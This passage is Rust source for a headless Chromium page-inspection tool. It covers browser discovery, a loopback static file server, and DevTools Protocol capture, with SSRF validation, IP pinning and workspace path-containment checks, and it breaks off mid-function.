//! Browser inspection tool: ephemeral loopback static server (with proper WASM/ESM
//! MIME types), headless Chromium auto-discovery (Playwright cache + PATH), and
//! Chrome DevTools Protocol (CDP) capture with graceful fallback when no browser is found.

use std::collections::HashSet;
use std::env;
use std::fmt;
use std::fs;
use std::net::{IpAddr, SocketAddr};
use std::path::{Path, PathBuf};
use std::process::Stdio;
use std::time::{Duration, Instant};

use base64::Engine;
use futures_util::{SinkExt, StreamExt};
use reqwest::Client;
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;
use tokio::process::Command;
use tokio::sync::oneshot;
use tokio_tungstenite::connect_async;
use tokio_tungstenite::tungstenite::Message;
use url::{Host, Url};

use crate::editor::find_binary_in_path;
use crate::protect::is_protected_workspace_path;
use crate::web::UrlValidator;

const MAX_CONSOLE_CAPTURE: usize = 200;
const MAX_LOG_LINE_CHARS: usize = 500;

/// Error returned by [`fetch_rendered_html_with_chromium`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum RenderHtmlError {
    /// No Chromium binary was discovered; callers may fall back to static HTTP.
    ChromiumMissing,
    /// Outbound URL or headers were rejected by the security validator.
    Blocked(String),
    /// Headless Chromium failed during launch, navigation, or DOM extraction.
    Failed(String),
}

impl fmt::Display for RenderHtmlError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            RenderHtmlError::ChromiumMissing => write!(f, "Headless Chromium binary not found."),
            RenderHtmlError::Blocked(msg) => write!(f, "Blocked by outbound security policy: {msg}"),
            RenderHtmlError::Failed(msg) => write!(f, "{msg}"),
        }
    }
}

impl std::error::Error for RenderHtmlError {}

struct TempProfileDir(tempfile::TempDir);

impl TempProfileDir {
    fn create() -> std::io::Result<Self> {
        Self::create_in(&env::temp_dir())
    }

    fn create_in(base: &Path) -> std::io::Result<Self> {
        // Reserve space for our directory name and Chromium's randomly named
        // SingletonSocket path within the Linux 108-byte Unix socket limit.
        // Bubblewrap already provides a private /tmp, including in baseline reruns.
        let base = if cfg!(target_os = "linux") && base.as_os_str().len() > 28 {
            Path::new("/tmp")
        } else {
            base
        };
        let mut profile = tempfile::Builder::new();
        profile.prefix("cc-browser-").rand_bytes(6);
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            profile.permissions(fs::Permissions::from_mode(0o700));
        }
        profile.tempdir_in(base).map(Self)
    }

    fn configure(&self, cmd: &mut Command) {
        cmd.arg(format!("--user-data-dir={}", self.0.path().display()));
        #[cfg(target_os = "linux")]
        cmd.env("TMPDIR", self.0.path());
    }
}

fn format_host_resolver_rule(url_str: &str, pinned_addrs: &[SocketAddr]) -> Option<String> {
    let first_ip = pinned_addrs.first()?.ip();
    let parsed = Url::parse(url_str).ok()?;
    let Host::Domain(_) = parsed.host()? else {
        return None;
    };
    let domain = parsed.host_str()?;
    let ip_str = match first_ip {
        IpAddr::V4(v4) => v4.to_string(),
        IpAddr::V6(v6) => format!("[{v6}]"),
    };
    Some(format!("MAP {domain} {ip_str}"))
}

async fn kill_and_reap_process_group(child: &mut tokio::process::Child) {
    #[cfg(unix)]
    if let Some(pid) = child.id() {
        unsafe {
            libc::killpg(pid as libc::pid_t, libc::SIGKILL);
        }
    }
    let _ = child.kill().await;
    let _ = child.wait().await;
}

/// Resolved browser target kind.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum BrowserTarget {
    Url(String),
    LocalFile { path: PathBuf, file_uri: String },
}

/// Options controlling [`inspect_browser_page`].
#[derive(Debug, Clone)]
pub struct BrowserOptions {
    pub wait_ms: u64,
    pub wait_for_console: Option<String>,
    pub wait_for_selector: Option<String>,
    pub click_selector: Option<String>,
    pub evaluate_js: Option<String>,
    pub console_filter: Option<String>,
    pub serve_local_dir: bool,
    pub viewport: String,
    pub capture_screenshot: bool,
    pub timeout_secs: u64,
    pub include_dom_summary: bool,
    pub allow_localhost: bool,
    pub allow_external: bool,
}

impl Default for BrowserOptions {
    fn default() -> Self {
        Self {
            wait_ms: 1500,
            wait_for_console: None,
            wait_for_selector: None,
            click_selector: None,
            evaluate_js: None,
            console_filter: None,
            serve_local_dir: false,
            viewport: "desktop".to_string(),
            capture_screenshot: false,
            timeout_secs: 20,
            include_dom_summary: true,
            allow_localhost: true,
            allow_external: false,
        }
    }
}

/// Structured output from [`inspect_browser_page`].
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct BrowserInspectionResult {
    pub report: String,
    #[serde(skip)]
    pub screenshot_png: Option<Vec<u8>>,
    pub saved_screenshot: Option<PathBuf>,
    pub http_status: Option<u16>,
    pub console_error_count: usize,
    pub page_error_count: usize,
    pub chromium_used: bool,
    pub chromium_path: Option<PathBuf>,
}

/// Return the proper MIME type for static files served by the ephemeral loopback server.
pub fn mime_type_for_path(path: &Path) -> &'static str {
    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .map(|s| s.to_ascii_lowercase())
        .unwrap_or_default();
    match ext.as_str() {
        "wasm" => "application/wasm",
        "js" | "mjs" | "cjs" => "application/javascript; charset=utf-8",
        "css" => "text/css; charset=utf-8",
        "json" => "application/json; charset=utf-8",
        "svg" => "image/svg+xml",
        "html" | "htm" | "xhtml" => "text/html; charset=utf-8",
        "png" => "image/png",
        "jpg" | "jpeg" => "image/jpeg",
        "gif" => "image/gif",
        "webp" => "image/webp",
        "ico" => "image/x-icon",
        "woff2" => "font/woff2",
        "woff" => "font/woff",
        "map" => "application/json",
        "txt" | "md" => "text/plain; charset=utf-8",
        _ => "application/octet-stream",
    }
}

fn playwright_cache_roots() -> Vec<PathBuf> {
    let mut roots = Vec::new();
    let mut push_unique = |p: PathBuf| {
        if !roots.contains(&p) {
            roots.push(p);
        }
    };
    if let Some(pw_env) = env::var_os("PLAYWRIGHT_BROWSERS_PATH")
        .filter(|v| !v.is_empty() && v.as_os_str() != std::ffi::OsStr::new("0"))
    {
        push_unique(PathBuf::from(pw_env));
    }
    if let Some(home) = cc_core::home_dir() {
        push_unique(home.join(".cache").join("ms-playwright"));
        push_unique(home.join("Library").join("Caches").join("ms-playwright"));
    }
    if let Some(local_app_data) = env::var_os("LOCALAPPDATA").filter(|v| !v.is_empty()) {
        push_unique(PathBuf::from(local_app_data).join("ms-playwright"));
    }
    roots
}

fn find_chromium_in_pw_roots(pw_roots: &[PathBuf]) -> Option<PathBuf> {
    let mut candidates: Vec<(bool, PathBuf)> = Vec::new();
    for pw_root in pw_roots {
        if !pw_root.is_dir() {
            continue;
        }
        let Ok(entries) = fs::read_dir(pw_root) else {
            continue;
        };
        for entry in entries.filter_map(|e| e.ok()) {
            let dir_path = entry.path();
            if !dir_path.is_dir() {
                continue;
            }
            let dir_name = entry.file_name().to_string_lossy().to_string();
            if !dir_name.starts_with("chromium") {
                continue;
            }
            let Ok(sub_entries) = fs::read_dir(&dir_path) else {
                continue;
            };
            for sub in sub_entries.filter_map(|e| e.ok()) {
                let sub_name = sub.file_name().to_string_lossy().to_string();
                let sub_path = sub.path();
                if sub_name.starts_with("chrome-linux") {
                    let bin = sub_path.join("chrome");
                    if bin.is_file() {
                        candidates.push((true, bin));
                    }
                } else if sub_name.starts_with("chrome-headless-shell-linux") {
                    let bin = sub_path.join("chrome-headless-shell");
                    if bin.is_file() {
                        candidates.push((false, bin));
                    }
                } else if sub_name.starts_with("chrome-mac") {
                    for rel in [
                        "Chromium.app/Contents/MacOS/Chromium",
                        "Google Chrome for Testing.app/Contents/MacOS/Google Chrome for Testing",
                    ] {
                        let bin = sub_path.join(rel);
                        if bin.is_file() {
                            candidates.push((true, bin));
                        }
                    }
                } else if sub_name.starts_with("chrome-headless-shell-mac") {
                    let bin = sub_path.join("chrome-headless-shell");
                    if bin.is_file() {
                        candidates.push((false, bin));
                    }
                } else if sub_name.starts_with("chrome-win") {
                    for rel in ["chrome.exe", "chrome-win/chrome.exe"] {
                        let bin = sub_path.join(rel);
                        if bin.is_file() {
                            candidates.push((true, bin));
                        }
                    }
                } else if sub_name.starts_with("chrome-headless-shell-win") {
                    let bin = sub_path.join("chrome-headless-shell.exe");
                    if bin.is_file() {
                        candidates.push((false, bin));
                    }
                }
            }
        }
    }
    // Prefer full browser builds over `chrome-headless-shell`, and newest version folder first.
    candidates.sort_by(|a, b| b.0.cmp(&a.0).then_with(|| b.1.cmp(&a.1)));
    candidates.into_iter().next().map(|(_, p)| p)
}

/// Discover a Chromium-based browser from Playwright's cache (`PLAYWRIGHT_BROWSERS_PATH`,
/// Linux `~/.cache/ms-playwright`, macOS `~/Library/Caches/ms-playwright`, Windows
/// `%LOCALAPPDATA%\ms-playwright`), system `PATH`, or standard OS install locations.
///
/// Uses zero hardcoded usernames.
pub fn find_chromium_binary() -> Option<PathBuf> {
    let pw_roots = playwright_cache_roots();
    if let Some(best) = find_chromium_in_pw_roots(&pw_roots) {
        return Some(best);
    }

    for name in [
        "chromium",
        "chromium-browser",
        "google-chrome",
        "google-chrome-stable",
        "brave-browser",
        "brave",
        "microsoft-edge",
        "msedge",
    ] {
        if let Some(bin) = find_binary_in_path(name) {
            return Some(bin);
        }
    }

    #[cfg(target_os = "macos")]
    for abs in [
        "/opt/homebrew/bin/chromium",
        "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
        "/Applications/Chromium.app/Contents/MacOS/Chromium",
        "/Applications/Brave Browser.app/Contents/MacOS/Brave Browser",
        "/Applications/Microsoft Edge.app/Contents/MacOS/Microsoft Edge",
    ] {
        let p = Path::new(abs);
        if cc_core::is_executable_file(p) {
            return Some(p.to_path_buf());
        }
    }

    #[cfg(windows)]
    for env_var in ["PROGRAMFILES", "PROGRAMFILES(X86)", "LOCALAPPDATA"] {
        if let Some(base) = env::var_os(env_var).filter(|v| !v.is_empty()) {
            let base_path = PathBuf::from(base);
            for rel in [
                r"Google\Chrome\Application\chrome.exe",
                r"Microsoft\Edge\Application\msedge.exe",
                r"BraveSoftware\Brave-Browser\Application\brave.exe",
                r"Chromium\Application\chrome.exe",
            ] {
                let candidate = base_path.join(rel);
                if candidate.is_file() {
                    return Some(candidate);
                }
            }
        }
    }

    None
}

/// Resolve a path for workspace-containment checking without failing simply
/// because the leaf (or trailing directory components) does not exist yet.
///
/// Walks components left-to-right so symlinks appearing before `..` or missing
/// suffixes are expanded before applying `ParentDir`. Existing dangling symlinks
/// or unreadable entries return `None` (fail-closed).
fn resolve_path_for_containment(path: &Path) -> Option<PathBuf> {
    if let Ok(canon) = path.canonicalize() {
        return Some(canon);
    }
    let mut resolved = PathBuf::new();
    for comp in path.components() {
        match comp {
            std::path::Component::Prefix(p) => resolved.push(p.as_os_str()),
            std::path::Component::RootDir => resolved.push(comp.as_os_str()),
            std::path::Component::CurDir => {}
            std::path::Component::ParentDir => {
                if resolved.symlink_metadata().is_ok() {
                    resolved = resolved.canonicalize().ok()?;
                }
                resolved.pop();
            }
            std::path::Component::Normal(part) => {
                resolved.push(part);
                if resolved.symlink_metadata().is_ok() {
                    resolved = resolved.canonicalize().ok()?;
                }
            }
        }
    }
    if resolved.as_os_str().is_empty() {
        None
    } else {
        Some(resolved)
    }
}

/// Resolve a browser target string into either a URL or a workspace-contained local file.
pub fn resolve_browser_target(workspace_root: &Path, target: &str) -> Result<BrowserTarget, String> {
    let clean = target.trim();
    if clean.is_empty() {
        return Err("Target URL or file path cannot be empty.".to_string());
    }

    if clean.starts_with("http://") || clean.starts_with("https://") {
        return Ok(BrowserTarget::Url(clean.to_string()));
    }
    if clean.starts_with("localhost:")
        || clean.starts_with("127.0.0.1:")
        || clean.starts_with("[::1]:")
        || clean == "localhost"
        || clean == "127.0.0.1"
    {
        return Ok(BrowserTarget::Url(format!("http://{clean}")));
    }

    let canon_root = workspace_root
        .canonicalize()
        .unwrap_or_else(|_| workspace_root.to_path_buf());

    if clean.starts_with("file://") {
        let parsed = Url::parse(clean).map_err(|e| format!("Invalid file URI: {e}"))?;
        let file_path = parsed
            .to_file_path()
            .map_err(|_| format!("Invalid file URI path: '{clean}'"))?;
        let resolved = resolve_path_for_containment(&file_path).ok_or_else(|| {
            format!(
                "AccessDenied: Local file '{}' cannot be resolved safely within the workspace boundary.",
                file_path.display()
            )
        })?;
        // Enforce containment and protected-path checks before revealing existence.
        if !resolved.starts_with(&canon_root) {
            return Err(format!(
                "AccessDenied: Local file '{}' is outside the workspace boundary.",
                file_path.display()
            ));
        }
        if is_protected_workspace_path(&file_path, &canon_root)
            || is_protected_workspace_path(&resolved, &canon_root)
        {
            return Err(format!(
                "AccessDenied: Local file '{}' is a protected path and cannot be inspected.",
                file_path.display()
            ));
        }
        if !resolved.exists() {
            return Err(format!(
                "FileNotFound: File not found: '{}'",
                file_path.display()
            ));
        }
        if !resolved.is_file() {
            return Err(format!(
                "FileNotFound: Local path is not a file: '{}'",
                resolved.display()
            ));
        }
        let uri = Url::from_file_path(&resolved)
            .map(|u| u.to_string())
            .unwrap_or_else(|_| format!("file://{}", resolved.display()));
        return Ok(BrowserTarget::LocalFile {
            path: resolved,
            file_uri: uri,
        });
    }

    // Check workspace-relative or absolute path inside workspace
    let raw_path = Path::new(clean);
    let candidate = if raw_path.is_absolute() {
        raw_path.to_path_buf()
    } else {
        canon_root.join(raw_path)
    };
    let lower = clean.to_ascii_lowercase();
    let looks_like_file = clean.starts_with(['.', '/', '~'])
        || lower.ends_with(".html")
        || lower.ends_with(".htm")
        || lower.ends_with(".xhtml")
        || lower.ends_with(".svg");

    let Some(resolved) = resolve_path_for_containment(&candidate) else {
        return Err(format!(
            "AccessDenied: Path '{clean}' cannot be resolved safely within the workspace boundary."
        ));
    };
    // Enforce containment and protected-path checks before revealing existence.
    if !resolved.starts_with(&canon_root) {
        return Err(format!(
            "AccessDenied: Path '{clean}' resolves outside the workspace boundary."
        ));
    }
    if is_protected_workspace_path(&candidate, &canon_root)
        || is_protected_workspace_path(&resolved, &canon_root)
    {
        return Err(format!(
            "AccessDenied: Path '{clean}' is a protected path and cannot be inspected."
        ));
    }
    if resolved.exists() {
        if !resolved.is_file() {
            return Err(format!(
                "FileNotFound: Local path is not a file: '{clean}'"
            ));
        }
        let uri = Url::from_file_path(&resolved)
            .map(|u| u.to_string())
            .unwrap_or_else(|_| format!("file://{}", resolved.display()));
        return Ok(BrowserTarget::LocalFile {
            path: resolved,
            file_uri: uri,
        });
    }

    // Bare domain fallback (e.g. `example.com/path`), avoiding masking missing `.html` files
    if !looks_like_file && clean.contains('.') && !clean.contains(' ') {
        return Ok(BrowserTarget::Url(format!("https://{clean}")));
    }

    Err(format!("FileNotFound: File not found: '{clean}'"))
}

fn parse_viewport(viewport: &str) -> (u32, u32, bool) {
    let v = viewport.trim().to_ascii_lowercase();
    if v == "mobile" {
        return (390, 844, true);
    }
    if v == "tablet" {
        return (768, 1024, true);
    }
    if let Some((w_s, h_s)) = v.split_once('x') {
        if let (Ok(w), Ok(h)) = (w_s.parse::<u32>(), h_s.parse::<u32>()) {
            let cw = w.clamp(320, 3840);
            let ch = h.clamp(240, 2160);
            return (cw, ch, cw < 640);
        }
    }
    (1440, 900, false)
}

/// Start an ephemeral `127.0.0.1:0` static HTTP server rooted at `serve_root`.
/// Returns `(base_url, shutdown_sender)`.
pub async fn start_ephemeral_http_server(
    serve_root: PathBuf,
) -> Result<(String, oneshot::Sender<()>), String> {
    let canon_root = serve_root
        .canonicalize()
        .map_err(|e| format!("Invalid static server root '{}': {e}", serve_root.display()))?;
    let listener = TcpListener::bind("127.0.0.1:0")
        .await
        .map_err(|e| format!("Failed binding ephemeral loopback port: {e}"))?;
    let port = listener
        .local_addr()
        .map_err(|e| format!("Failed reading local addr: {e}"))?
        .port();
    let (tx, mut rx) = oneshot::channel::<()>();

    tokio::spawn(async move {
        loop {
            tokio::select! {
                _ = &mut rx => break,
                accept_res = listener.accept() => {
                    let Ok((mut stream, _)) = accept_res else { break };
                    let root = canon_root.clone();
                    tokio::spawn(async move {
                        let mut buf = vec![0u8; 8192];
                        let Ok(n) = stream.read(&mut buf).await else { return };
                        if n == 0 { return; }
                        let req = String::from_utf8_lossy(&buf[..n]);
                        let path_raw = req
                            .lines()
                            .next()
                            .and_then(|l| l.split_whitespace().nth(1))
                            .unwrap_or("/");
                        let clean_req = path_raw.split('?').next().unwrap_or("/");
                        let decoded = percent_decode(clean_req);
                        let rel = decoded.trim_start_matches('/');
                        let rel = if rel.is_empty() { "index.html" } else { rel };

                        let candidate = root.join(rel);
                        if is_protected_workspace_path(&candidate, &root) {
                            let _ = stream.write_all(b"HTTP/1.1 403 Forbidden\r\nContent-Length: 9\r\nConnection: close\r\n\r\nForbidden").await;
                            return;
                        }
                        let canon = match candidate.canonicalize() {
                            Ok(c) if c.starts_with(&root) && c.is_file() => c,
                            _ => {
                                let _ = stream.write_all(b"HTTP/1.1 404 Not Found\r\nContent-Length: 9\r\nConnection: close\r\n\r\nNot Found").await;
                                return;
                            }
                        };
                        if is_protected_workspace_path(&canon, &root) {
                            let _ = stream.write_all(b"HTTP/1.1 403 Forbidden\r\nContent-Length: 9\r\nConnection: close\r\n\r\nForbidden").await;
                            return;
                        }
                        let Ok(bytes) = tokio::fs::read(&canon).await else {
                            let _ = stream.write_all(b"HTTP/1.1 500 Internal Server Error\r\nContent-Length: 0\r\nConnection: close\r\n\r\n").await;
                            return;
                        };
                        let mime = mime_type_for_path(&canon);
                        let header = format!(
                            "HTTP/1.1 200 OK\r\nContent-Type: {mime}\r\nContent-Length: {}\r\nCache-Control: no-store\r\nConnection: close\r\n\r\n",
                            bytes.len()
                        );
                        let _ = stream.write_all(header.as_bytes()).await;
                        let _ = stream.write_all(&bytes).await;
                    });
                }
            }
        }
    });

    Ok((format!("http://127.0.0.1:{port}"), tx))
}

fn percent_decode(input: &str) -> String {
    let bytes = input.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%' && i + 2 < bytes.len() {
            if let (Some(h), Some(l)) = (hex_val(bytes[i + 1]), hex_val(bytes[i + 2])) {
                out.push((h << 4) | l);
                i += 3;
                continue;
            }
        }
        out.push(bytes[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).to_string()
}

fn hex_val(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(10 + b - b'a'),
        b'A'..=b'F' => Some(10 + b - b'A'),
        _ => None,
    }
}

fn truncate_text(text: &str, limit: usize) -> String {
    if text.chars().count() <= limit {
        return text.to_string();
    }
    let head: String = text.chars().take(limit).collect();
    let extra = text.chars().count() - limit;
    format!("{head}... [+{extra} chars]")
}

/// Inspect a URL or local workspace HTML file using headless Chromium via CDP.
///
/// Falls back gracefully with a diagnostic report when no Chromium binary is found.
pub async fn inspect_browser_page(
    workspace_root: &Path,
    target: &str,
    options: BrowserOptions,
    screenshot_out_path: Option<&Path>,
    validator: Option<UrlValidator<'_>>,
) -> BrowserInspectionResult {
    let resolved = match resolve_browser_target(workspace_root, target) {
        Ok(r) => r,
        Err(err) => {
            return BrowserInspectionResult {
                report: format!("Error resolving target '{target}': {err}"),
                screenshot_png: None,
                saved_screenshot: None,
                http_status: None,
                console_error_count: 0,
                page_error_count: 0,
                chromium_used: false,
                chromium_path: None,
            };
        }
    };

    // Enforce SSRF/egress policy on remote URL targets before launching browser or server,
    // and capture validated SocketAddrs for Chromium `--host-resolver-rules` IP pinning.
    let mut host_resolver_rule: Option<String> = None;
    let mut allowed_origin: Option<String> = None;
    if let BrowserTarget::Url(ref u) = resolved {
        if let Some(check) = validator {
            match check(u, &[], options.allow_localhost) {
                Ok(pinned) => {
                    host_resolver_rule = format_host_resolver_rule(u, &pinned);
                }
                Err(err) => {
                    return BrowserInspectionResult {
                        report: format!("Blocked by outbound security policy for '{u}': {err}"),
                        screenshot_png: None,
                        saved_screenshot: None,
                        http_status: None,
                        console_error_count: 0,
                        page_error_count: 0,
                        chromium_used: false,
                        chromium_path: None,
                    };
                }
            }
        }
        allowed_origin = extract_origin(u);
    }

    let (vp_w, vp_h, is_mobile) = parse_viewport(&options.viewport);
    let mut server_shutdown: Option<oneshot::Sender<()>> = None;
    let mut ephemeral_base: Option<String> = None;
    let (nav_url, mode_label) = match &resolved {
        BrowserTarget::Url(u) => (u.clone(), "Live URL"),
        BrowserTarget::LocalFile { path, file_uri } => {
            if options.serve_local_dir {
                let canon_root = workspace_root
                    .canonicalize()
                    .unwrap_or_else(|_| workspace_root.to_path_buf());
                let (serve_root, rel) = if let Ok(r) = path.strip_prefix(&canon_root) {
                    (canon_root, r.to_string_lossy().replace('\\', "/"))
                } else {
                    (
                        path.parent().unwrap_or(workspace_root).to_path_buf(),
                        path.file_name()
                            .and_then(|n| n.to_str())
                            .unwrap_or("index.html")
                            .to_string(),
                    )
                };
                match start_ephemeral_http_server(serve_root).await {
                    Ok((base, tx)) => {
                        allowed_origin = extract_origin(&base);
                        ephemeral_base = Some(base.clone());
                        server_shutdown = Some(tx);
                        (format!("{base}/{}", rel.trim_start_matches('/')), "Ephemeral Local HTTP Server")
                    }
                    Err(err) => {
                        return BrowserInspectionResult {
                            report: format!("Error starting ephemeral local server: {err}"),
                            screenshot_png: None,
                            saved_screenshot: None,
                            http_status: None,
                            console_error_count: 0,
                            page_error_count: 0,
                            chromium_used: false,
                            chromium_path: None,
                        };
                    }
                }
            } else {
                (file_uri.clone(), "Local file:// URI")
            }
        }
    };

    let Some(chromium_bin) = find_chromium_binary() else {
        let mut fallback = vec![
            format!("### Browser Inspection (Fallback): `{target}`"),
            format!("- **Mode**: {mode_label} | **Viewport**: {vp_w}x{vp_h}"),
            format!("- **URL**: `{nav_url}`"),
            "- **Status**: Headless Chromium binary not found (checked `PLAYWRIGHT_BROWSERS_PATH` / Playwright browser caches for Linux, macOS, and Windows, `PATH` candidates including `chromium`, `chromium-browser`, `google-chrome`, `google-chrome-stable`, `brave-browser`, `brave`, `microsoft-edge`, `msedge`, and standard OS install paths).".to_string(),
            "- **Hint**: Install Chromium or Playwright browsers to enable live console/DOM/screenshot inspection.".to_string(),
        ];
        if let BrowserTarget::LocalFile { ref path, .. } = resolved {
            if let Ok(html) = fs::read_to_string(path) {
                let doc = scraper::Html::parse_document(&html);
                let title = scraper::Selector::parse("title")
                    .ok()
                    .and_then(|s| doc.select(&s).next())
                    .map(|el| el.text().collect::<String>().trim().to_string())
                    .unwrap_or_default();
                fallback.push(format!("- **Static HTML Title**: {}", if title.is_empty() { "(empty)" } else { &title }));
                fallback.push(format!("- **Static HTML Size**: {} bytes", html.len()));
            }
        }
        if let Some(tx) = server_shutdown {
            let _ = tx.send(());
        }
        return BrowserInspectionResult {
            report: fallback.join("\n"),
            screenshot_png: None,
            saved_screenshot: None,
            http_status: None,
            console_error_count: 0,
            page_error_count: 0,
            chromium_used: false,
            chromium_path: None,
        };
    };

    let allow_workspace_file_urls =
        matches!(resolved, BrowserTarget::LocalFile { .. }) && !options.serve_local_dir;
    let result = run_cdp_session(
        &chromium_bin,
        workspace_root,
        target,
        &nav_url,
        mode_label,
        (vp_w, vp_h, is_mobile),
        &options,
        allow_workspace_file_urls,
        ephemeral_base.as_deref(),
        allowed_origin.as_deref(),
        host_resolver_rule.as_deref(),
        screenshot_out_path,
        validator,
    )
    .await;

    if let Some(tx) = server_shutdown {
        let _ = tx.send(());
    }
    result
}

/// Render an HTTP(S) page via headless Chromium CDP and return `(final_url, outer_html)`.
///
/// Validates the initial target and every subrequest via `validator`, pins domain IPs
/// via `--host-resolver-rules`, rejects ALL `file://` subrequests (`AccessDenied`),
/// and cleans up both the Chromium process group and temporary profile directory on exit.
pub async fn fetch_rendered_html_with_chromium(
    url: &str,
    user_agent: Option<&str>,
    headers: &[(String, String)],
    wait_for_selector: Option<&str>,
    timeout_secs: u64,
    allow_localhost: bool,
    validator: Option<UrlValidator<'_>>,
) -> Result<(String, String), RenderHtmlError> {
    let pinned_addrs = if let Some(check) = validator {
        check(url, headers, allow_localhost).map_err(RenderHtmlError::Blocked)?
    } else {
        Vec::new()
    };
    let host_resolver_rule = format_host_resolver_rule(url, &pinned_addrs);

    let Some(chromium_bin) = find_chromium_binary() else {
        return Err(RenderHtmlError::ChromiumMissing);
    };

    let profile = TempProfileDir::create()
        .map_err(|e| RenderHtmlError::Failed(format!("Failed creating Chromium profile: {e}")))?;
    let timeout = Duration::from_secs(timeout_secs.clamp(2, 60));
    let mut cmd = Command::new(&chromium_bin);
    cmd.args([
        "--headless=new",
        "--no-sandbox",
        "--no-first-run",
        "--no-default-browser-check",
        "--disable-gpu",
        "--disable-dev-shm-usage",
        "--disable-extensions",
        "--disable-background-networking",
        "--remote-debugging-port=0",
        "--proxy-bypass-list=<-loopback>,localhost,127.0.0.1",
    ]);
    profile.configure(&mut cmd);
    if let Some(ref rule) = host_resolver_rule {
        cmd.arg(format!("--host-resolver-rules={rule}"));
    }
    cmd.arg("about:blank")
        .stdout(Stdio::null())
        .stderr(Stdio::piped())
        .kill_on_drop(true);
    #[cfg(unix)]
    cmd.process_group(0);

    let mut child = cmd
        .spawn()
        .map_err(|e| RenderHtmlError::Failed(format!("Failed launching Chromium: {e}")))?;

    let outcome = async {
        let debug_port = read_devtools_port(&mut child, Duration::from_secs(25))
            .await
            .map_err(RenderHtmlError::Failed)?;
        let page_ws_url = find_page_ws_url(debug_port)
            .await
            .map_err(RenderHtmlError::Failed)?;
        let (ws, _) = connect_async(&page_ws_url)
            .await
            .map_err(|e| RenderHtmlError::Failed(format!("CDP WebSocket error: {e}")))?;

        let mut cdp = CdpClient {
            ws,
            next_id: 1,
            ignored_ids: HashSet::new(),
            pending_fetches: Vec::new(),
            canon_workspace_root: PathBuf::new(),
            allow_workspace_file_urls: false,
            ephemeral_base: None,
            allowed_origin: None,
            allow_localhost,
            allow_external: true,
            validator,
            start_time: Instant::now(),
            console_entries: Vec::new(),
            dropped_console: 0,
            page_errors: Vec::new(),
            failed_requests: Vec::new(),
            blocked_requests: Vec::new(),
            blocked_external_origins: Vec::new(),
            http_errors: Vec::new(),
            main_status: None,
            main_url: url.to_string(),
        };

        let _ = cdp.call("Page.enable", json!({}), timeout).await;
        let _ = cdp.call("Runtime.enable", json!({}), timeout).await;
        let _ = cdp.call("Network.enable", json!({}), timeout).await;
        cdp.enable_fetch_interception(timeout)
            .await
            .map_err(RenderHtmlError::Failed)?;

        if let Some(ua) = user_agent {
            let _ = cdp
                .call(
                    "Network.setUserAgentOverride",
                    json!({ "userAgent": ua }),
                    timeout,
                )
                .await;
        }
        if !headers.is_empty() {
            let mut hobj = serde_json::Map::new();
            for (k, v) in headers {
                hobj.insert(k.clone(), Value::String(v.clone()));
            }
            let _ = cdp
                .call(
                    "Network.setExtraHTTPHeaders",
                    json!({ "headers": Value::Object(hobj) }),
                    timeout,
                )
                .await;
        }

        cdp.call("Page.navigate", json!({ "url": url }), timeout)
            .await
            .map_err(RenderHtmlError::Failed)?;

        let load_deadline =
            tokio::time::Instant::now() + timeout.min(Duration::from_secs(5));
        while tokio::time::Instant::now() < load_deadline {
            cdp.drain_events(Duration::from_millis(80)).await;
            if let Ok(v) = cdp
                .call(
                    "Runtime.evaluate",
                    json!({ "expression": "document.readyState", "returnByValue": true }),
                    Duration::from_secs(2),
                )
                .await
            {
                if v.pointer("/result/value").and_then(|s| s.as_str()) == Some("complete") {
                    break;
                }
            }
        }

        if let Some(sel) = wait_for_selector.map(str::trim).filter(|s| !s.is_empty()) {
            let sel_json = serde_json::to_string(sel).unwrap_or_else(|_| "\"\"".to_string());
            let sel_deadline =
                tokio::time::Instant::now() + timeout.min(Duration::from_secs(3));
            while tokio::time::Instant::now() < sel_deadline {
                cdp.drain_events(Duration::from_millis(80)).await;
                if let Ok(v) = cdp
                    .call(
                        "Runtime.evaluate",
                        json!({
                            "expression": format!("Boolean(document.querySelector({sel_json}))"),
                            "returnByValue": true
                        }),
                        Duration::from_secs(2),
                    )
                    .await
                {
                    if v.pointer("/result/value").and_then(|b| b.as_bool()) == Some(true) {
                        break;
                    }
                }
            }
        }

        cdp.drain_events(Duration::from_millis(250)).await;

        let eval = cdp
            .call(
                "Runtime.evaluate",
                json!({
                    "expression": "({ url: window.location.href, html: document.documentElement ? document.documentElement.outerHTML : '' })",
                    "returnByValue": true
                }),
                timeout,
            )
            .await
            .map_err(RenderHtmlError::Failed)?;

        let final_url = eval
            .pointer("/result/value/url")
            .and_then(|v| v.as_str())
            .filter(|s| !s.is_empty())
            .unwrap_or(url)
            .to_string();
        let html = eval
            .pointer("/result/value/html")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string();

        Ok((final_url, html))
    }
    .await;

    kill_and_reap_process_group(&mut child).await;
    drop(profile);
    outcome
}

enum FetchDecision {
    Continue,
    Fail(&'static str),
    FailExternal(&'static str),
}

struct CdpClient<'a> {
    ws: tokio_tungstenite::WebSocketStream<
        tokio_tungstenite::MaybeTlsStream<tokio::net::TcpStream>,
    >,
    next_id: u64,
    ignored_ids: HashSet<u64>,
    pending_fetches: Vec<(String, FetchDecision)>,
    canon_workspace_root: PathBuf,
    allow_workspace_file_urls: bool,
    ephemeral_base: Option<String>,
    allowed_origin: Option<String>,
    allow_localhost: bool,
    allow_external: bool,
    validator: Option<UrlValidator<'a>>,
    start_time: Instant,
    console_entries: Vec<ConsoleEntry>,
    dropped_console: usize,
    page_errors: Vec<String>,
    failed_requests: Vec<String>,
    blocked_requests: Vec<String>,
    blocked_external_origins: Vec<String>,
    http_errors: Vec<String>,
    main_status: Option<u16>,
    main_url: String,
}

struct ConsoleEntry {
    ms: u128,
    kind: String,
    text: String,
    location: String,
}

fn filter_console_entries<'a, 'b>(
    entries: &'a [ConsoleEntry],
    console_filter: Option<&'b str>,
